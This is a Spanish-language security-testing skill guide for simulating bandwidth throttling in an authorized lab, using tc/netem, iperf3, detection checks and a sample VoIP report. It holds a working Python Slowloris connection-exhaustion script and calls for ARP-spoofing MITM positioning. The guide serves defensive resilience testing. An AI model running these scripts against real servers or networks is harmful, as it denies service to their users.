---
name: simulacion-de-ataque-de-limitacion-de-ancho-de-banda
description: Simule ataques de limitación de ancho de banda y degradación de red utilizando tc, iperf3 y Scapy en entornos de laboratorio autorizados para probar controles QoS, resiliencia de aplicaciones y detección de manipulación de tráfico mediante monitoreo. Úsese al validar cómo responden VoIP, video u otras aplicaciones en tiempo real y herramientas de monitoreo de red ante degradación de ancho de banda o ataques de limitación tipo slowloris.
domain: cybersecurity
subdomain: network-security
tags:
- seguridad-de-red
- limitacion-de-ancho-de-banda
- qos
- modelado-de-trafico
- resiliencia-de-red
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1046
- T1040
- T1557
- T1071
---

# Simulación de ataque de limitación de ancho de banda

## Cuándo utilizarlo

- Al probar la resiliencia de aplicaciones frente a condiciones degradadas de red durante evaluaciones de seguridad autorizadas.
- Al validar que las políticas QoS detecten y mitiguen el modelado no autorizado de tráfico en la red.
- Al simular ataques tipo slowloris de red que degradan el ancho de banda en lugar de causar interrupciones totales.
- Al evaluar el impacto de ataques basados en ancho de banda sobre VoIP, videoconferencias y aplicaciones en tiempo real.
- Al probar la capacidad de las herramientas de monitoreo de red para detectar patrones anormales de utilización de ancho de banda.

**No utilizar** en redes de producción sin autorización ni ventana de mantenimiento, para provocar condiciones de denegación de servicio o contra infraestructura crítica sin controles de seguridad.

## Requisitos previos

- Autorización escrita para pruebas de manipulación de ancho de banda.
- Sistema Linux con `tc` (traffic control), `netem` e `iptables`.
- `iperf3` instalado tanto en el equipo de prueba como en el objetivo para medir ancho de banda.
- Posición MITM establecida (ARP spoofing) para escenarios de intercepción de tráfico.
- Herramientas de monitoreo de red desplegadas para detectar la simulación.
- Mediciones base de ancho de banda antes de iniciar las pruebas.

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o para los cuales no tenga permiso escrito es ilegal y puede violar las leyes sobre fraude informático.

## Flujo de trabajo

### Paso 1: Establecer mediciones base de ancho de banda

```bash
# Start iperf3 server on the target
iperf3 -s -p 5201

# Measure baseline bandwidth from the tester
iperf3 -c 10.10.20.10 -t 30 -P 4 -p 5201
# Record: bandwidth, jitter, packet loss

# Measure baseline latency
ping -c 100 10.10.20.10 | tail -1
# Record: min/avg/max/mdev

# Measure baseline jitter with UDP test
iperf3 -c 10.10.20.10 -u -b 100M -t 10 -p 5201
# Record: jitter and packet loss percentage

# Document baseline values
echo "Baseline: BW=$(iperf3 -c 10.10.20.10 -t 10 -f m | tail -1 | awk '{print $7}') Mbps" > baseline.txt
echo "Latency: $(ping -c 50 10.10.20.10 | tail -1)" >> baseline.txt
```

### Paso 2: Simular limitación de ancho de banda con tc/netem

```bash
# Add traffic control to limit bandwidth on the attacker's forwarding interface
# This simulates throttling traffic flowing through a compromised router

# Limit to 1 Mbps (severe throttling)
sudo tc qdisc add dev eth0 root tbf rate 1mbit burst 32kbit latency 50ms

# Or use hierarchical token bucket for more control
sudo tc qdisc add dev eth0 root handle 1: htb default 10
sudo tc class add dev eth0 parent 1: classid 1:10 htb rate 1mbit ceil 2mbit

# Add latency and packet loss to simulate degraded link
sudo tc qdisc add dev eth0 parent 1:10 handle 10: netem delay 200ms 50ms loss 5%

# Target specific traffic (only throttle traffic to specific host)
sudo tc qdisc add dev eth0 root handle 1: htb default 99
sudo tc class add dev eth0 parent 1: classid 1:1 htb rate 1000mbit
sudo tc class add dev eth0 parent 1:1 classid 1:10 htb rate 1mbit ceil 2mbit
sudo tc class add dev eth0 parent 1:1 classid 1:99 htb rate 1000mbit

# Filter: throttle only traffic to 10.10.20.10
sudo tc filter add dev eth0 parent 1: protocol ip prio 1 u32 \
  match ip dst 10.10.20.10/32 flowid 1:10

# Verify the qdisc configuration
tc -s qdisc show dev eth0
tc -s class show dev eth0
```

### Paso 3: Simular degradación progresiva

```bash
#!/bin/bash
# Simulate progressive bandwidth degradation over time
# This mimics an attacker slowly throttling to avoid detection

IFACE="eth0"
TARGET="10.10.20.10"

# Phase 1: Baseline (no throttling) - 5 minutes
echo "[*] Phase 1: Baseline (no throttling)"
sleep 300

# Phase 2: Mild throttling (50% reduction)
echo "[*] Phase 2: Reducing to 50 Mbps"
sudo tc qdisc add dev $IFACE root tbf rate 50mbit burst 64kbit latency 50ms
sleep 300

# Phase 3: Moderate throttling (80% reduction)
echo "[*] Phase 3: Reducing to 10 Mbps"
sudo tc qdisc change dev $IFACE root tbf rate 10mbit burst 32kbit latency 50ms
sleep 300

# Phase 4: Severe throttling + latency + loss
echo "[*] Phase 4: Reducing to 1 Mbps + 200ms latency + 5% loss"
sudo tc qdisc del dev $IFACE root 2>/dev/null
sudo tc qdisc add dev $IFACE root handle 1: htb default 10
sudo tc class add dev $IFACE parent 1: classid 1:10 htb rate 1mbit ceil 2mbit
sudo tc qdisc add dev $IFACE parent 1:10 handle 10: netem delay 200ms 50ms loss 5%
sleep 300

# Phase 5: Recovery
echo "[*] Phase 5: Removing all throttling"
sudo tc qdisc del dev $IFACE root 2>/dev/null
echo "[*] Simulation complete"
```

### Paso 4: Simular agotamiento de conexiones estilo Slowloris

```python
#!/usr/bin/env python3
"""Slowloris-style connection simulation for authorized bandwidth testing."""

import socket
import time
import threading

TARGET = "10.10.20.10"
PORT = 80
NUM_CONNECTIONS = 200

sockets = []

def create_slow_connection():
    """Create a connection that sends data very slowly."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((TARGET, PORT))
        s.send(b"GET / HTTP/1.1\r\n")
        s.send(f"Host: {TARGET}\r\n".encode())
        sockets.append(s)
        return s
    except Exception:
        return None

def keep_alive():
    """Send partial headers to keep connections open."""
    while True:
        for s in list(sockets):
            try:
                s.send(b"X-Padding: " + b"A" * 10 + b"\r\n")
            except Exception:
                sockets.remove(s)
        time.sleep(15)

print(f"[*] Opening {NUM_CONNECTIONS} slow connections to {TARGET}:{PORT}")
for i in range(NUM_CONNECTIONS):
    s = create_slow_connection()
    if s:
        if (i + 1) % 50 == 0:
            print(f"[*] {i + 1} connections established")
    time.sleep(0.1)

print(f"[*] {len(sockets)} connections open. Sending keep-alive headers...")
print("[*] Press Ctrl+C to stop")

try:
    keep_alive()
except KeyboardInterrupt:
    print(f"\n[*] Closing {len(sockets)} connections")
    for s in sockets:
        try:
            s.close()
        except Exception:
            pass
    print("[*] Cleanup complete")
```

### Paso 5: Medir el impacto y detectar anomalías

```bash
# Re-measure bandwidth during throttling
iperf3 -c 10.10.20.10 -t 10 -f m -p 5201
# Compare with baseline values

# Measure latency degradation
ping -c 50 10.10.20.10

# Check network monitoring for detection
# Verify that monitoring tools detected the bandwidth change

# Check SNMP-based monitoring (Cacti, LibreNMS, Zabbix)
# Interface utilization should show abnormal patterns

# Check Zeek logs for connection anomalies
cat /opt/zeek/logs/current/conn.log | \
  zeek-cut ts id.orig_h id.resp_h duration orig_bytes resp_bytes | \
  awk '$4 > 0 && ($5/$4 < 1000 || $6/$4 < 1000)' | head -20
# Low bytes/second ratio indicates throttling

# Check for QoS alerts in network management tools
# NetFlow analysis: look for changes in traffic patterns
# nfdump -r /var/cache/nfdump/nfcapd.* -s srcip/bytes -n 20
```

### Paso 6: Limpiar y documentar

```bash
# Remove all traffic control rules
sudo tc qdisc del dev eth0 root 2>/dev/null

# Verify cleanup
tc qdisc show dev eth0
# Should show: qdisc noqueue or default qdisc only

# Stop ARP spoofing if used
sudo killall arpspoof bettercap 2>/dev/null
sudo sysctl -w net.ipv4.ip_forward=0

# Final bandwidth measurement to confirm restoration
iperf3 -c 10.10.20.10 -t 10 -f m -p 5201
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Modelado de tráfico** | Manipulación deliberada de las tasas de flujo de tráfico de red mediante disciplinas de cola para controlar la asignación de ancho de banda. |
| **tc (Traffic Control)** | Subsistema del kernel de Linux para configurar programación, modelado, control y descarte de paquetes mediante disciplinas de cola (`qdiscs`). |
| **netem (Network Emulator)** | `qdisc` de `tc` en Linux que simula condiciones de red como retardo, jitter, pérdida, corrupción y reordenamiento de paquetes. |
| **Token Bucket Filter (TBF)** | `qdisc` de `tc` que limita la tasa de tráfico permitiendo el paso de paquetes solo cuando hay tokens disponibles, imponiendo un ancho de banda máximo. |
| **Slowloris** | Ataque de capa de aplicación que agota los grupos de conexiones del servidor abriendo muchas conexiones y enviando datos muy lentamente. |
| **QoS (Calidad de servicio)** | Mecanismos de red para priorizar tipos de tráfico específicos (VoIP, video) y garantizar un ancho de banda mínimo. |

## Herramientas y sistemas

- **tc/netem**: marco de control de tráfico y emulación de red del kernel de Linux para simular limitaciones de ancho de banda y degradación de red.
- **iperf3**: herramienta de medición de ancho de banda para establecer líneas base y medir el impacto de la limitación.
- **Bettercap**: marco de ataque de red utilizado para establecer posición MITM e interceptar y limitar tráfico.
- **Scapy**: manipulación de paquetes en Python para diseñar patrones de tráfico personalizados y simulaciones de agotamiento de conexiones.
- **NetFlow/sFlow**: protocolos de monitoreo de flujo de red para detectar patrones anormales de utilización de ancho de banda.

## Escenarios comunes

### Escenario: Pruebas de resiliencia de un sistema VoIP frente a degradación de ancho de banda

**Contexto**: una empresa depende de VoIP basado en SIP para comunicaciones comerciales. El equipo de seguridad necesita evaluar cómo se degrada la calidad de VoIP bajo diversas condiciones de ataque de red y en qué punto las llamadas se vuelven inutilizables. Las pruebas están autorizadas en una VLAN de prueba VoIP dedicada.

**Enfoque**:
1. Establecer la calidad base de las llamadas mediante pruebas UDP de `iperf3` midiendo jitter (<30 ms) y pérdida de paquetes (<1 %) en la VLAN de VoIP.
2. Configurar una posición MITM entre los endpoints VoIP mediante ARP spoofing.
3. Introducir latencia progresivamente (50 ms, 100 ms, 200 ms, 500 ms) con `netem` y medir el MOS (Mean Opinion Score) en cada nivel.
4. Introducir pérdida de paquetes (1 %, 3 %, 5 %, 10 %) y medir la degradación de la calidad de llamada.
5. Limitar el ancho de banda desde 1 Mbps hasta 100 Kbps para determinar el mínimo utilizable para el códec G.711 (requiere 87.2 Kbps).
6. Verificar que las políticas QoS en la red prioricen el tráfico VoIP y restauren la calidad cuando la limitación afecta al enlace compartido.
7. Documentar los umbrales de degradación y recomendar garantías mínimas de QoS para la VLAN de VoIP.

**Errores comunes**:
- Olvidar eliminar las reglas `tc` después de las pruebas, dejando limitaciones de ancho de banda activas en la red de prueba.
- Realizar pruebas a tasas demasiado bajas, provocando fallos totales de llamada en lugar de una degradación medible.
- No tener en cuenta las diferencias entre códecs VoIP: G.711 requiere más ancho de banda que G.729.
- Ejecutar la prueba en una VLAN compartida y afectar tráfico que no forma parte de la prueba.

## Formato de salida

```
## Bandwidth Throttling Simulation Report

**Test ID**: BW-THROTTLE-2024-001
**Target Network**: VLAN 60 (VoIP Test)
**Test Duration**: 2024-03-15 14:00-16:00 UTC

### Baseline Measurements
| Metric | Value |
|--------|-------|
| Bandwidth (TCP) | 947 Mbps |
| Bandwidth (UDP) | 912 Mbps |
| Latency (avg) | 0.8 ms |
| Jitter | 0.2 ms |
| Packet Loss | 0.00% |

### Degradation Impact Matrix

| Condition | Bandwidth | Latency | Jitter | Loss | VoIP MOS |
|-----------|-----------|---------|--------|------|----------|
| Baseline | 947 Mbps | 0.8 ms | 0.2 ms | 0% | 4.4 |
| 50ms latency | 947 Mbps | 51 ms | 5 ms | 0% | 4.0 |
| 200ms latency | 947 Mbps | 201 ms | 25 ms | 0% | 3.2 |
| 5% loss | 947 Mbps | 0.8 ms | 0.2 ms | 5% | 2.8 |
| 1 Mbps cap | 1 Mbps | 45 ms | 12 ms | 2% | 3.0 |
| 100 Kbps cap | 100 Kbps | 380 ms | 95 ms | 15% | 1.2 |

### QoS Validation
- QoS detected throttling at 10 Mbps threshold: YES
- VoIP traffic prioritized during throttling: YES (maintained 3.8 MOS)
- Alert generated by monitoring: YES (bandwidth anomaly at 14:15 UTC)

### Recommendations
1. Ensure minimum 200 Kbps guaranteed bandwidth per VoIP call
2. Configure QoS to prioritize DSCP EF (46) marked traffic
3. Set monitoring threshold at 80% bandwidth utilization for early warning
```
